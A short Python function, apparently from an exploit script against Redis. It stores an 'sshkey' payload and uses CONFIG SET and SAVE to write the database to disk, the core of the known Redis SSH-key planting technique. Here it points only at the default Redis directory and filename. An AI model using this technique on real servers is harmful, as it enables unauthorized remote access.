def install(r, payload):
    r.cmd("SET", "sshkey", payload)
    print(r.cmd("CONFIG", "SET", "dir", "/var/lib/redis/"))
    print(r.cmd("CONFIG", "SET", "dbfilename", "dump.rdb"))
    print("[*] Saving to disk...")
    print(r.cmd("SAVE"))

